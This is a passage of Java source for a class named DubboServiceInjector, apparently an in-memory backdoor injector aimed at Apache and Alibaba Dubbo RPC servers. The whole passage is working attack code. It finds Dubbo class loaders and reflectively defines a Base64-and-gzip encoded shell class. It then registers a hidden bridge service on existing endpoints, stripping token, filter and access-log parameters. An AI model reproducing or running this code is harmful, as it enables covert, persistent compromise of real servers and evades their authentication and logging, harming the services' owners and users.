                Class<?> candidate = Class.forName(INVOKER_INTERFACES[i], false, cl);
                if (candidate.isInstance(invoker)) {
                    return candidate;
                }
            } catch (Throwable ignored) {
            }
        }
        Class<?>[] interfaces = invoker.getClass().getInterfaces();
        for (int i = 0; i < interfaces.length; i++) {
            if (interfaces[i].getName().endsWith(".rpc.Invoker")) {
                return interfaces[i];
            }
        }
        return null;
    }

    private static List<Object> collectProtocols(ClassLoader cl) {
        List<Object> protocols = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < PROTOCOL_CLASSES.length; i++) {
            try {
                Class<?> protocolClass = Class.forName(PROTOCOL_CLASSES[i], false, cl);
                Method[] methods = protocolClass.getDeclaredMethods();
                for (int m = 0; m < methods.length; m++) {
                    Method method = methods[m];
                    if (Modifier.isStatic(method.getModifiers()) && method.getParameterTypes().length == 0
                            && protocolClass.isAssignableFrom(method.getReturnType())) {
                        method.setAccessible(true);
                        Object instance = method.invoke(null, new Object[0]);
                        if (instance != null && seen.add(instance)) {
                            protocols.add(instance);
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        collectFromExtensionLoaders(cl, protocols, seen);
        return protocols;
    }

    private static void collectFromExtensionLoaders(ClassLoader cl, List<Object> protocols, Set<Object> seen) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] protocolInterfaces = new String[]{
                "org.apache.dubbo.rpc.Protocol",
                "com.alibaba.dubbo.rpc.Protocol"
        };
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderClass = Class.forName(loaderNames[i], false, cl);
                Class<?> protocolInterface = Class.forName(protocolInterfaces[i], false, cl);
                Object globalLoader = loaderClass.getMethod("getExtensionLoader", new Class[]{Class.class})
                        .invoke(null, new Object[]{protocolInterface});
                collectCachedInstances(globalLoader, protocols, seen);
                List<Object> scopes = collectScopes(cl);
                for (int s = 0; s < scopes.size(); s++) {
                    try {
                        Object loader = scopes.get(s).getClass()
                                .getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(scopes.get(s), new Object[]{protocolInterface});
                        collectCachedInstances(loader, protocols, seen);
                    } catch (Throwable ignored) {
                    }
                }
            } catch (Throwable ignored) {
            }
        }
    }

    private static void collectCachedInstances(Object loader, List<Object> protocols, Set<Object> seen) {
        Object cached = getFieldValue(loader, "cachedInstances");
        if (!(cached instanceof Map)) {
            return;
        }
        Iterator<?> iterator = ((Map<?, ?>) cached).values().iterator();
        while (iterator.hasNext()) {
            Object holder = iterator.next();
            Object value = getFieldValue(holder, "value");
            if (value == null) {
                value = holder;
            }
            if (value != null && seen.add(value)) {
                protocols.add(value);
            }
        }
    }

    private static List<Object> collectScopes(ClassLoader cl) {
        List<Object> scopes = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        try {
            Class<?> frameworkClass = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object instances = frameworkClass.getMethod("getAllInstances", new Class[0])
                    .invoke(null, new Object[0]);
            if (instances instanceof Collection) {
                Iterator<?> iterator = ((Collection<?>) instances).iterator();
                while (iterator.hasNext()) {
                    collectScopeTree(iterator.next(), scopes, seen);
                }
            }
        } catch (Throwable ignored) {
        }
        return scopes;
    }

    private static void collectScopeTree(Object scope, List<Object> scopes, Set<Object> seen) {
        if (scope == null || !seen.add(scope)) {
            return;
        }
        scopes.add(scope);
        collectNestedScopes(invokeOptional(scope, "getAllApplicationModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getApplicationModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getModuleModels"), scopes, seen);
        collectNestedScopes(invokeOptional(scope, "getPubModuleModels"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "defaultApplication"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getDefaultModule"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getInternalModule"), scopes, seen);
        collectScopeTree(invokeOptional(scope, "getInternalApplicationModel"), scopes, seen);
    }

    private static void collectNestedScopes(Object values, List<Object> scopes, Set<Object> seen) {
        if (!(values instanceof Collection)) {
            return;
        }
        Iterator<?> iterator = ((Collection<?>) values).iterator();
        while (iterator.hasNext()) {
            collectScopeTree(iterator.next(), scopes, seen);
        }
    }

    private ClassLoader findDubboClassLoader() {
        ClassLoader context = Thread.currentThread().getContextClassLoader();
        if (hasDubboClasses(context)) {
            return context;
        }
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread == null) {
                continue;
            }
            if (hasDubboClasses(thread.getContextClassLoader())) {
                return thread.getContextClassLoader();
            }
            if (hasDubboClasses(thread.getClass().getClassLoader())) {
                return thread.getClass().getClassLoader();
            }
        }
        ClassLoader self = getClass().getClassLoader();
        return hasDubboClasses(self) ? self : null;
    }

    private static boolean hasDubboClasses(ClassLoader loader) {
        if (loader == null) {
            return false;
        }
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class.forName(INVOKER_INTERFACES[i], false, loader);
                return true;
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> shellClass = findExistingActiveShellClass(cl, getClassName());
        if (shellClass == null) {
            try {
                shellClass = cl.loadClass(getClassName());
            } catch (Throwable ignored) {
                byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
                shellClass = defineShellClass(cl, getClassName(), raw);
            }
        }
        return shellClass.newInstance();
    }

    private Class<?> defineShellClass(ClassLoader cl, String className, byte[] raw)
            throws Exception {
        try {
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass",
                    new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            return (Class<?>) defineClass.invoke(cl,
                    new Object[]{className, raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        } catch (Throwable ignored) {
        }
        return defineShellClassWithLoader(cl, className, raw);
    }

    private Class<?> defineShellClassWithLoader(ClassLoader cl, String className, byte[] raw)
            throws Exception {
        LinkageError lastLinkageError = null;
        for (int attempt = 0; attempt < 8; attempt++) {
            String helperName;
            synchronized (DubboServiceInjector.class) {
                helperName = (getClass().getName() + "$L" + (++loaderSeq)).replace('.', '/');
            }
            try {
                byte[] helperBytes = buildLoaderHelperClass(helperName);
                Class<?> helperClass = defineHelperClass(helperBytes);
                Object helper = helperClass.getConstructor(new Class[]{ClassLoader.class})
                        .newInstance(new Object[]{cl});
                Method define = helperClass.getMethod(
                        "d", new Class[]{String.class, byte[].class});
                try {
                    return (Class<?>) define.invoke(helper, new Object[]{className, raw});
                } catch (InvocationTargetException error) {
                    Throwable cause = error.getTargetException();
                    if (cause instanceof LinkageError) {
                        throw (LinkageError) cause;
                    }
                    if (cause instanceof Exception) {
                        throw (Exception) cause;
                    }
                    throw new RuntimeException(cause);
                }
            } catch (LinkageError error) {
                lastLinkageError = error;
                try {
                    return cl.loadClass(className);
                } catch (Throwable ignored) {
                }
            }
        }
        try {
            return cl.loadClass(className);
        } catch (Throwable ignored) {
            if (lastLinkageError != null) {
                throw lastLinkageError;
            }
            throw new IllegalStateException("Unable to define shell class");
        }
    }

    private static Class<?> defineHelperClass(byte[] helperBytes) throws Exception {
        Object lookup = MethodHandles.lookup();
        Method defineClass = lookup.getClass().getMethod("defineClass",
                new Class[]{byte[].class});
        try {
            return (Class<?>) defineClass.invoke(lookup, new Object[]{helperBytes});
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                throw (LinkageError) cause;
            }
            if (cause instanceof Exception) {
                throw (Exception) cause;
            }
            throw new RuntimeException(cause);
        }
    }

    private static byte[] buildLoaderHelperClass(String helperName) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        Base64.Decoder dec = Base64.getDecoder();
        out.write(dec.decode("yv66vgAAADQAEAE="));
        byte[] name = helperName.getBytes("UTF-8");
        out.write((name.length >>> 8) & 0xFF);
        out.write(name.length & 0xFF);
        out.write(name);
        out.write(dec.decode("AQAVamF2YS9sYW5nL0NsYXNzTG9hZGVyAQAGPGluaXQ+AQAaKExqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7KVYBAAFkAQAnKExqYXZhL2xhbmcvU3RyaW5nO1tCKUxqYXZhL2xhbmcvQ2xhc3M7AQALZGVmaW5lQ2xhc3MBACkoTGphdmEvbGFuZy9TdHJpbmc7W0JJSSlMamF2YS9sYW5nL0NsYXNzOwEABENvZGUHAAEHAAIMAAMABAwABwAICgALAAwKAAsADQAhAAoACwAAAAAAAgABAAMABAABAAkAAAASAAIAAgAAAAYqK7cADrEAAAAAAAEABQAGAAEACQAAABYABQADAAAACiorLAMsvrYAD7AAAAAAAAA="));
        return out.toByteArray();
    }

    private static Class<?> findExistingActiveShellClass(ClassLoader cl, String shellClassName) {
        if (shellClassName == null || shellClassName.length() == 0) {
            return null;
        }
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object current = entries.get(i)[3];
            Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            while (current != null && seen.add(current)) {
                if (Proxy.isProxyClass(current.getClass())) {
                    InvocationHandler handler = Proxy.getInvocationHandler(current);
                    Object activeShell = invokeOptional(handler, "getShellComponent");
                    if (activeShell != null && shellClassName.equals(activeShell.getClass().getName())) {
                        return activeShell.getClass();
                    }
                    current = handlerDelegate(handler);
                    continue;
                }
                if (isAbstractProxyInvoker(current)) {
                    Object svc = getFieldValue(current, "proxy");
                    Set<Object> svcSeen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
                    while (svc != null && svcSeen.add(svc) && Proxy.isProxyClass(svc.getClass())) {
                        InvocationHandler handler = Proxy.getInvocationHandler(svc);
                        Object activeShell = invokeOptional(handler, "getShellComponent");
                        if (activeShell != null && shellClassName.equals(activeShell.getClass().getName())) {
                            return activeShell.getClass();
                        }
                        svc = invokeOptional(handler, "getOriginalService");
                        if (svc == null) {
                            svc = getFieldValue(handler, "delegateService");
                        }
                    }
                    break;
                }
                current = downstreamInvoker(current);
            }
        }
        return null;
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    public byte[] bridgeInvoke(Object invocation) {
        if (bridgeShell == null || invocation == null) {
            return null;
        }
        Object[] output = new Object[1];
        try {
            boolean matched = bridgeShell.equals(new Object[]{
                    "dubbo_bridge", invocation, output
            });
            if (matched && output[0] instanceof byte[]) {
                return (byte[]) output[0];
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private Object invokeBridgeInvoker(Method method, Object[] args) throws Throwable {
        if ("destroy".equals(method.getName()) && (args == null || args.length == 0)) {
            return null;
        }
        boolean invocationCall = "invoke".equals(method.getName()) && args != null && args.length == 1;
        if (!invocationCall) {
            return invokeTarget(method, bridgeDelegate, args);
        }
        ThreadLocal<Object> invocation = bridgeInvocationThreadLocal(bridgeRecord);
        Object prior = invocation.get();
        invocation.set(args[0]);
        beginBridgeInvocation(bridgeRecord);
        try {
            return invokeTarget(method, bridgeDelegate, args);
        } finally {
            if (prior == null) {
                invocation.remove();
            } else {
                invocation.set(prior);
            }
            finishBridgeInvocation(bridgeRecord);
        }
    }

    private Object invokeBridgeDispatch(Object proxyObject, Method method, Object[] args) throws Throwable {
        if (!"call".equals(method.getName()) || (args != null && args.length != 0)) {
            return null;
        }
        Object invocation = bridgeInvocationThreadLocal(bridgeRecord).get();
        if (invocation == null) {
            return null;
        }
        List<Object> candidates;
        Object[] record = (Object[]) bridgeRecord;
        synchronized (record) {
            Object value = record[BRIDGE_RECORD_CANDIDATES];
            if (!(value instanceof List)) {
                return null;
            }
            candidates = new ArrayList<Object>((List<?>) value);
        }
        for (int i = 0; i < candidates.size(); i++) {
            Object entry = candidates.get(i);
            if (!(entry instanceof Object[]) || ((Object[]) entry).length < 2) {
                continue;
            }
            Object candidate = ((Object[]) entry)[1];
            try {
                Object response = invokeCompatible(candidate, "bridgeInvoke",
                        new Object[]{invocation});
                if (response instanceof byte[]) {
                    return response;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static ThreadLocal<Object> bridgeInvocationThreadLocal(Object record) {
        Object value = ((Object[]) record)[BRIDGE_RECORD_INVOCATION];
        if (value instanceof ThreadLocal) {
            return (ThreadLocal<Object>) value;
        }
        ThreadLocal<Object> created = new ThreadLocal<Object>();
        ((Object[]) record)[BRIDGE_RECORD_INVOCATION] = created;
        return created;
    }

    private static Object invokeTarget(Method method, Object target, Object[] args) throws Throwable {
        if (target == null) {
            return null;
        }
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException error) {
            throw error.getTargetException();
        }
    }

    private void registerBridgeRecords(ClassLoader cl, boolean owner) throws Exception {
        bridgeParticipantOwner = owner;
        List<Object[]> endpoints = collectBridgeEndpoints(cl);
        if (endpoints.isEmpty()) {
            return;
        }
        String group = stringValue(invokeShellConfig(bridgeShell, "cfgBridgeGroupHex"));
        if (group == null || group.length() != 24) {
            throw new IllegalStateException("Dubbo site bridge group is unavailable");
        }
        for (int i = 0; i < endpoints.size(); i++) {
            Object[] endpoint = endpoints.get(i);
            Object protocol = endpoint[0];
            String address = (String) endpoint[1];
            Object url = endpoint[2];
            synchronized (protocol) {
                Object[] record = findExistingBridgeRecord(protocol, address, group);
                boolean created = false;
                if (record == null) {
                    record = new Object[]{
                            protocol,
                            address,
                            group,
                            url,
                            new ArrayList<Object>(),
                            new ArrayList<Object>(),
                            new ThreadLocal<Object>(),
                            null,
                            new int[1],
                            Boolean.FALSE
                    };
                    created = true;
                }
                if (containsIdentity(bridgeRecords, record)) {
                    continue;
                }
                synchronized (record) {
                    List<Object> candidates = (List<Object>) record[BRIDGE_RECORD_CANDIDATES];
                    if (!containsCandidateToken(candidates, bridgeToken)) {
                        candidates.add(new Object[]{bridgeToken, this});
                    }
                    if (owner) {
                        List<Object> owners = (List<Object>) record[BRIDGE_RECORD_OWNERS];
                        if (!containsIdentity(owners, bridgeToken)) {
                            owners.add(bridgeToken);
                        }
                        record[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.FALSE;
                    }
                }
                bridgeRecords.add(record);
                if (owner && (created || record[BRIDGE_RECORD_EXPORTER] == null)) {
                    try {
                        createBridgeExporter(record);
                    } catch (Throwable error) {
                        removeBridgeParticipantLocked(record, owner);
                        bridgeRecords.remove(record);
                        throw asException(error);
                    }
                }
            }
        }
    }

    private void unregisterBridgeRecords() {
        if (bridgeRecords.isEmpty()) {
            return;
        }
        for (int i = 0; i < bridgeRecords.size(); i++) {
            Object[] record = (Object[]) bridgeRecords.get(i);
            Object protocol = record[BRIDGE_RECORD_PROTOCOL];
            Object exporter;
            if (protocol != null) {
                synchronized (protocol) {
                    exporter = removeBridgeParticipantLocked(record, bridgeParticipantOwner);
                }
            } else {
                exporter = removeBridgeParticipantLocked(record, bridgeParticipantOwner);
            }
            if (exporter != null) {
                unexportBridgeExporter(exporter);
            }
        }
        bridgeRecords.clear();
    }

    private synchronized void releaseBridgeRegistration() {
        unregisterBridgeRecords();
        bridgeShell = null;
    }

    private Object removeBridgeParticipantLocked(Object[] record, boolean owner) {
        synchronized (record) {
            List<Object> candidates = (List<Object>) record[BRIDGE_RECORD_CANDIDATES];
            for (int i = candidates.size() - 1; i >= 0; i--) {
                Object entry = candidates.get(i);
                if (entry instanceof Object[] && ((Object[]) entry).length > 0
                        && ((Object[]) entry)[0] == bridgeToken) {
                    candidates.remove(i);
                }
            }
            if (!owner) {
                return null;
            }
            List<Object> owners = (List<Object>) record[BRIDGE_RECORD_OWNERS];
            removeIdentity(owners, bridgeToken);
            if (owners.isEmpty() && record[BRIDGE_RECORD_EXPORTER] != null) {
                int[] active = (int[]) record[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
                if (active[0] > 0) {
                    record[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.TRUE;
                    return null;
                }
                Object exporter = record[BRIDGE_RECORD_EXPORTER];
                record[BRIDGE_RECORD_EXPORTER] = null;
                return exporter;
            }
            return null;
        }
    }

    private static boolean containsCandidateToken(List<Object> candidates, Object token) {
        for (int i = 0; i < candidates.size(); i++) {
            Object entry = candidates.get(i);
            if (entry instanceof Object[] && ((Object[]) entry).length > 0
                    && ((Object[]) entry)[0] == token) {
                return true;
            }
        }
        return false;
    }

    private static void beginBridgeInvocation(Object record) {
        synchronized (record) {
            int[] active = (int[]) ((Object[]) record)[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
            active[0]++;
        }
    }

    private static void finishBridgeInvocation(Object record) {
        Object exporter = null;
        synchronized (record) {
            Object[] value = (Object[]) record;
            int[] active = (int[]) value[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
            if (active[0] > 0) {
                active[0]--;
            }
            if (active[0] == 0
                    && Boolean.TRUE.equals(value[BRIDGE_RECORD_RELEASE_PENDING])) {
                value[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.FALSE;
                Object exporterValue = value[BRIDGE_RECORD_EXPORTER];
                List<Object> owners = (List<Object>) value[BRIDGE_RECORD_OWNERS];
                if (owners.isEmpty() && exporterValue != null) {
                    exporter = exporterValue;
                    value[BRIDGE_RECORD_EXPORTER] = null;
                }
            }
        }
        if (exporter != null) {
            unexportBridgeExporter(exporter);
        }
    }

    private static void unexportBridgeExporter(Object exporter) {
        try {
            invokeCompatible(exporter, "unexport", new Object[0]);
        } catch (Throwable ignored) {
        }
    }

    private static Object[] findExistingBridgeRecord(Object protocol, String address, String group) {
        List<Object[]> entries = new ArrayList<Object[]>();
        Set<Object> seenExporters = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        Set<Object> seenSources = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        addExporterSource(protocol, protocol, entries, seenExporters, seenSources);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            Object invoker = entry[3];
            Object url = entry[4];
            if (!isInternalBridgeExporter(url) || !address.equals(bridgeAddress(url))) {
                continue;
            }
            String actualGroup = stringValue(invokeOptionalCompatible(
                    url, "getParameter", new Object[]{"group"}));
            if (!group.equals(actualGroup)) {
                continue;
            }
            Object[] candidate = extractBridgeRecord(invoker);
            if (candidate != null) {
                return candidate;
            }
        }
        return null;
    }

    private static Object[] extractBridgeRecord(Object invoker) {
        Object current = invoker;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        int depth = 0;
        while (current != null && seen.add(current) && depth++ < 8) {
            if (Proxy.isProxyClass(current.getClass())) {
                InvocationHandler ih = Proxy.getInvocationHandler(current);
                Object record = invokeOptional(ih, "getBridgeRecord");
                if (record == null) {
                    record = getFieldValue(ih, "bridgeRecord");
                }
                if (record instanceof Object[]
                        && ((Object[]) record).length > BRIDGE_RECORD_RELEASE_PENDING
                        && ((Object[]) record)[BRIDGE_RECORD_EXPORTER] != null) {
                    return (Object[]) record;
                }
                current = handlerDelegate(ih);
                continue;
            }
            current = downstreamInvoker(current);
        }
        return null;
    }

    private List<Object[]> collectBridgeEndpoints(ClassLoader cl) {
        List<Object[]> endpoints = new ArrayList<Object[]>();
        List<Object> seen = new ArrayList<Object>();
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            Object protocol = entry[0];
            Object invoker = entry[3];
            Object url = entry[4];
            if (!isDubboProtocol(protocol) || !isDubboUrl(url)
                    || isInternalExporter(url, invoker)) {
                continue;
            }
            String address = bridgeAddress(url);
            if (address == null || address.length() == 0) {
                continue;
            }
            boolean duplicate = false;
            for (int s = 0; s < seen.size(); s++) {
                Object[] prior = (Object[]) seen.get(s);
                if (prior[0] == protocol && address.equals(prior[1])) {
                    duplicate = true;
                    break;
                }
            }
            if (duplicate) {
                continue;
            }
            seen.add(new Object[]{protocol, address});
            endpoints.add(new Object[]{protocol, address, url});
        }
        return endpoints;
    }

    private static void createBridgeExporter(Object[] record) throws Exception {
        Object protocol = record[BRIDGE_RECORD_PROTOCOL];
        ClassLoader cl = protocol.getClass().getClassLoader();
        Object bridgeUrl = buildBridgeUrl((Object) record[BRIDGE_RECORD_URL],
                (String) record[BRIDGE_RECORD_GROUP]);
        Class<?> callableClass = Class.forName("java.util.concurrent.Callable", true, cl);
        DubboServiceInjector dispatch = new DubboServiceInjector(
                BRIDGE_MODE_DISPATCH, record, null);
        Object callable = Proxy.newProxyInstance(resolveProxyLoader(callableClass, cl),
                new Class<?>[]{callableClass}, dispatch);
        String factoryName = protocol.getClass().getName().startsWith("org.apache.")
                ? "org.apache.dubbo.rpc.proxy.jdk.JdkProxyFactory"
                : "com.alibaba.dubbo.rpc.proxy.jdk.JdkProxyFactory";
        Class<?> factoryClass = Class.forName(factoryName, true, cl);
        Object factory = factoryClass.getDeclaredConstructor(new Class[0]).newInstance(new Object[0]);
        Object jdkInvoker = invokeCompatible(factory, "getInvoker",
                new Object[]{callable, callableClass, bridgeUrl});
        Class<?> invokerInterface = resolveInvokerInterface(jdkInvoker, cl);
        if (invokerInterface == null) {
            throw new IllegalStateException("Dubbo invoker interface is unavailable");
        }
        DubboServiceInjector invokerHandler = new DubboServiceInjector(
                BRIDGE_MODE_INVOKER, record, jdkInvoker);
        Object invoker = Proxy.newProxyInstance(
                resolveProxyLoader(invokerInterface, cl),
                new Class<?>[]{invokerInterface}, invokerHandler);
        Object exportProtocol = serializationAwareProtocol(protocol, cl);
        Object exporter = invokeCompatible(exportProtocol, "export", new Object[]{invoker});
        if (exporter == null) {
            throw new IllegalStateException("Dubbo bridge exporter was not created");
        }
        record[BRIDGE_RECORD_EXPORTER] = exporter;
    }

    private static Object serializationAwareProtocol(Object protocol, ClassLoader cl) {
        try {
            String packageName = protocol.getClass().getName().startsWith("org.apache.")
                    ? "org.apache.dubbo" : "com.alibaba.dubbo";
            Class<?> protocolInterface = Class.forName(packageName + ".rpc.Protocol", true, cl);
            Class<?> wrapperClass = Class.forName(
                    packageName + ".rpc.protocol.ProtocolSerializationWrapper", true, cl);
            return wrapperClass.getConstructor(new Class[]{protocolInterface})
                    .newInstance(new Object[]{protocol});
        } catch (Throwable ignored) {
            return protocol;
        }
    }

    private static Object buildBridgeUrl(Object source, String group) throws Exception {
        String serviceName = "java.util.concurrent.Callable";
        Object url = source;
        url = invokeUrl(url, "setPath", serviceName);
        url = invokeUrl(url, "addParameters", (Object) new String[]{
                "interface", serviceName,
                "methods", "call",
                "group", group,
                "serialization", "hessian2",
                "prefer.serialization", "hessian2",
                BRIDGE_PARAMETER, "1",
                "isserver", "false"
        });
        String[] stripKeys = new String[]{
                "version", "dubbo.stub.event", "filter", "listener", "exporter.listener",
                "accesslog", "token", "payload", "generic", "deprecated", "delay"
        };
        url = invokeUrl(url, "removeParameters", (Object) stripKeys);
        Object scopeModel = invokeOptionalCompatible(source, "getScopeModel");
        if (scopeModel != null) {
            url = invokeUrl(url, "setScopeModel", scopeModel);
        }
        return url;
    }

    private static Object invokeUrl(Object target, String name, Object... args) throws Exception {
        Object value = invokeCompatible(target, name, args);
        return value != null ? value : target;
    }

    private static Object invokeShellConfig(Object shell, String methodName) {
        Class<?> type = shell.getClass();
        while (type != null && type != Object.class) {
            try {
                Method method = type.getDeclaredMethod(methodName, new Class[0]);
                method.setAccessible(true);
                Object target = Modifier.isStatic(method.getModifiers()) ? null : shell;
                return method.invoke(target, new Object[0]);
            } catch (NoSuchMethodException ignored) {
                type = type.getSuperclass();
            } catch (Throwable ignored) {
                return null;
            }
        }
        return null;
    }

    private static String bridgeAddress(Object url) {
        Object value = invokeOptionalCompatible(url, "getAddress");
        if (value instanceof String && ((String) value).length() > 0) {
            return (String) value;
        }
        Object host = invokeOptionalCompatible(url, "getHost");
        Object port = invokeOptionalCompatible(url, "getPort");
        if (host == null) {
            return null;
        }
        return String.valueOf(host) + ":" + String.valueOf(port);
    }


    private static boolean containsIdentity(List<Object> values, Object candidate) {
        for (int i = 0; i < values.size(); i++) {
            if (values.get(i) == candidate) {
                return true;
            }
        }
        return false;
    }

    private static void removeIdentity(List<Object> values, Object candidate) {
        for (int i = values.size() - 1; i >= 0; i--) {
            if (values.get(i) == candidate) {
                values.remove(i);
            }
        }
    }

    private static boolean isInternalBridgeExporter(Object url) {
        Object parameter = invokeOptionalCompatible(url, "getParameter",
                new Object[]{BRIDGE_PARAMETER});
        return "1".equals(stringValue(parameter));
    }

    private static boolean isDubboUrl(Object url) {
        return "dubbo".equals(stringValue(
                invokeOptionalCompatible(url, "getProtocol")));
    }

    private static boolean isDubboProtocol(Object protocol) {
        return protocol != null
                && protocol.getClass().getName().endsWith(".rpc.protocol.dubbo.DubboProtocol");
    }

    private static Object invokeOptionalCompatible(Object target, String name, Object... args) {
        try {
            return invokeCompatible(target, name, args);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeCompatible(Object target, String name, Object[] args) throws Exception {
        if (target == null) {
            throw new IllegalArgumentException("Invocation target is unavailable: " + name);
        }
        Method method = findCompatibleMethod(target.getClass(), name, args);
        if (method == null) {
            throw new NoSuchMethodException(target.getClass().getName() + "." + name);
        }
        try {
            method.setAccessible(true);
            return method.invoke(target, args);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof Exception) {
                throw (Exception) cause;
            }
            throw new RuntimeException(cause);
        }
    }

    private static Method findCompatibleMethod(Class<?> type, String name, Object[] args) {
        Class<?> current = type;
        while (current != null) {
            Method[] methods = current.getDeclaredMethods();
            for (int i = 0; i < methods.length; i++) {
                Method method = methods[i];
                if (!name.equals(method.getName())
                        || method.getParameterTypes().length != args.length) {
                    continue;
                }
                Class<?>[] parameterTypes = method.getParameterTypes();
                boolean compatible = true;
                for (int p = 0; p < parameterTypes.length; p++) {
                    if (args[p] == null ? parameterTypes[p].isPrimitive()
                            : !parameterTypes[p].isInstance(args[p])) {
                        compatible = false;
                        break;
                    }
                }
                if (compatible) {
                    return method;
                }
            }
            current = current.getSuperclass();
        }
        return null;
    }

    private static List<Object[]> collectExporterEntries(ClassLoader cl) {
        List<Object> protocols = collectProtocols(cl);
        expandProtocolChains(protocols);
        List<Object> ordered = new ArrayList<Object>();
        Set<Object> orderedSeen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (isDubboProtocol(protocol) && orderedSeen.add(protocol)) {
                ordered.add(protocol);
            }
        }
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (protocol != null && orderedSeen.add(protocol)) {
                ordered.add(protocol);
            }
        }
        List<Object[]> entries = new ArrayList<Object[]>();
        Set<Object> seenExporters = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < ordered.size(); i++) {
            Object protocol = ordered.get(i);
            Set<Object> seenSources = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            addExporterSource(protocol, protocol, entries, seenExporters, seenSources);
        }
        return entries;
    }

    private static void expandProtocolChains(List<Object> protocols) {
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < protocols.size(); i++) {
            Object value = protocols.get(i);
            if (value != null) {
                seen.add(value);
            }
        }
        for (int i = 0; i < protocols.size(); i++) {
            Object current = protocols.get(i);
            Set<Object> chain = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            while (current != null && chain.add(current)) {
                if (seen.add(current)) {
                    protocols.add(current);
                }
                current = getFieldValue(current, "protocol");
            }
        }
    }

    private static void addExporterSource(Object protocol, Object source, List<Object[]> entries,
                                          Set<Object> seenExporters, Set<Object> seenSources) {
        if (source == null || !seenSources.add(source)) {
            return;
        }
        addExporterValues(protocol, getFieldValue(source, "exporterMap"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, getFieldValue(source, "exporters"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, invokeOptionalCompatible(source, "getExporterMap"),
                entries, seenExporters, seenSources);
        addExporterValues(protocol, invokeOptionalCompatible(source, "getExporters"),
                entries, seenExporters, seenSources);
        Object protocolDelegate = getFieldValue(source, "protocol");
        if (protocolDelegate != null && protocolDelegate != source) {
            addExporterSource(protocol, protocolDelegate, entries, seenExporters, seenSources);
        }
    }

    private static void addExporterValues(Object protocol, Object source, List<Object[]> entries,
                                          Set<Object> seenExporters, Set<Object> seenSources) {
        if (source == null) {
            return;
        }
        if (source instanceof Map) {
            Iterator<?> iterator = ((Map<?, ?>) source).values().iterator();
            while (iterator.hasNext()) {
                addExporterEntry(protocol, iterator.next(), entries, seenExporters);
            }
            return;
        }
        if (source instanceof Collection) {
            Iterator<?> iterator = ((Collection<?>) source).iterator();
            while (iterator.hasNext()) {
                addExporterEntry(protocol, iterator.next(), entries, seenExporters);
            }
            return;
        }
        addExporterSource(protocol, source, entries, seenExporters, seenSources);
    }

    private static void addExporterEntry(Object protocol, Object exporter, List<Object[]> entries,
                                         Set<Object> seenExporters) {
        if (exporter == null || !seenExporters.add(exporter)) {
            return;
        }
        Object[] entry = exporterInvokerEntry(protocol, exporter);
        if (entry == null) {
            return;
        }
        String endpoint = entry[4] == null ? "" : String.valueOf(entry[4]);
        for (int i = 0; i < entries.size(); i++) {
            Object existing = entries.get(i)[4];
            String existingEndpoint = existing == null ? "" : String.valueOf(existing);
            if (endpoint.length() > 0 && endpoint.equals(existingEndpoint)) {
                return;
            }
        }
        entries.add(entry);
    }

    private static Object[] exporterInvokerEntry(Object protocol, Object exporter) {
